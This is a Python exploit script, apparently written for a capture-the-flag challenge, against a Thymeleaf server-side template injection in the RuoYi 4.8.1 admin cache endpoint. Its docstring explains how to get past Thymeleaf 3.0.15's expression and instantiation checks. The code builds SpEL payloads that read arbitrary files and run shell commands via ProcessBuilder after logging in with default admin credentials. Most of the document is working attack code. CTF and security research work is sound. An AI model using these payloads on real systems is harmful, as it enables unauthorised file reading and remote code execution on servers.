#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RuoYi 4.8.1 后台 Thymeleaf SSTI（CacheController#getNames）一键利用

用法:
    python3 exp.py http://127.0.0.1:8080
    python3 exp.py http://1.2.3.4:8080 -u admin -p admin123 --path /flag
    python3 exp.py http://1.2.3.4:8080 --cmd id

原理:
    CacheController#getNames 把用户输入的 fragment 直接拼进视图名:
        return prefix + "/cache::" + fragment;      // prefix = "monitor/cache"
    视图名 = monitor/cache/cache::<fragment>
    Thymeleaf 解析含 "::" 的视图名时会先做 __${...}__ 预处理求值，于是 fragment
    里的 SpEL 被执行 —— 这就是本题的注入点。

    Thymeleaf 3.0.15（RuoYi 4.8.1 实际依赖版本）有两道防护:
      1) SpringRequestUtils.checkViewNameNotInRequest —— 视图名/URI/请求参数中出现
         "$ * # @ ~" 紧跟 "{" 时直接拒绝。
         绕过: 写成 "$${"。containsExpression 在遇到第一个 '$' 后会把它后面那个字符
         当作"是否是 '{'"来消费，于是第二个 '$' 不会被重新识别为表达式起始符，
         整个检测直接返回 false，视图名与参数都被判为"无表达式"。
      2) SpringStandardExpressionUtils.containsSpELInstantiationOrStaticOrParam ——
         拦截 "T(" / "T (" / "new xxx" 等。
         绕过: "NeW"（大小写）+ 反射，完全不写 T( 与 new + 空格的形式。
"""
import argparse
import re
import sys

import requests

requests.packages.urllib3.disable_warnings()

CLS = "#request.getClass()"       # 借 HttpServletRequest 取得 java.lang.Class 作为反射入口


def wrap(expr: str) -> str:
    """把 SpEL 包成能通过 checkViewNameNotInRequest 的视图名"""
    return "__|$${" + expr + "}|__::.x"


def read_file_payload(path: str) -> str:
    """读任意文件，回显到响应体"""
    return wrap(
        "#response.getWriter().append("
        "NeW java.lang.String("
        f'{CLS}.forName("java.nio.file.Files")'
        f'.getMethod("readAllBytes",{CLS}.forName("java.nio.file.Path"))'
        f'.invoke(null,NeW java.io.File("{path}").toPath())'
        ")).flush()"
    )


def exec_payload(cmd: str) -> str:
    """
    命令执行。注意两点:
      1) 3.0.15 下 Runtime/Thread 的反射链会被拦（实测），改用 ProcessBuilder；
      2) 若依 XssFilter 会把入参里的 < > & 转义，所以命令里不要用重定向，改用 | tee
    """
    lit = cmd.replace("\\", "\\\\").replace('"', '\\"')
    return wrap(
        f'NeW java.lang.ProcessBuilder("/bin/sh","-c","{lit}")'
        '.redirectErrorStream(true)'
        '.redirectOutput(NeW java.io.File("/tmp/.o"))'
        '.start().waitFor()'
    )


def login(s: requests.Session, base: str, user: str, pwd: str) -> None:
    r = s.post(f"{base}/login",
               data={"username": user, "password": pwd, "rememberMe": "false"},
               timeout=20, verify=False)
    print(f"[*] POST /login -> HTTP {r.status_code}")
    try:
        data = r.json()
    except ValueError:
        print(f"[-] 登录返回非 JSON（验证码是否开启？）: {r.text[:200]}")
        sys.exit(1)
    if data.get("code") != 0:
        print(f"[-] 登录失败: {data}")
        sys.exit(1)
    print("[+] 登录成功（admin 会话已建立）")


def trigger(s: requests.Session, base: str, fragment: str) -> str:
    r = s.post(f"{base}/monitor/cache/getNames",
               data={"fragment": fragment}, timeout=20, verify=False)
    print(f"[*] POST /monitor/cache/getNames -> HTTP {r.status_code}, {len(r.content)} bytes")
    return r.text


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("url", help="靶机地址，例如 http://127.0.0.1:8080")
    ap.add_argument("-u", "--user", default="admin")
    ap.add_argument("-p", "--password", default="admin123")
    ap.add_argument("--path", default="/flag", help="要读取的文件，默认 /flag")
    ap.add_argument("--cmd", help="命令执行（输出从 /tmp/.o 读回）")
    args = ap.parse_args()

    base = args.url.rstrip("/")
    s = requests.Session()
    login(s, base, args.user, args.password)

    if args.cmd:
        trigger(s, base, exec_payload(args.cmd))
        body = trigger(s, base, read_file_payload("/tmp/.o"))
    else:
        body = trigger(s, base, read_file_payload(args.path))

    m = re.search(r"[A-Za-z0-9_]{2,20}\{[^}\r\n]{4,}\}", body)
    if m:
        print(f"\n[+] FLAG: {m.group(0)}")
        return

    print("\n[-] 回显未匹配到 flag，原始响应前 800 字节:")
    print(body[:800])
    sys.exit(2)


if __name__ == "__main__":
    main()
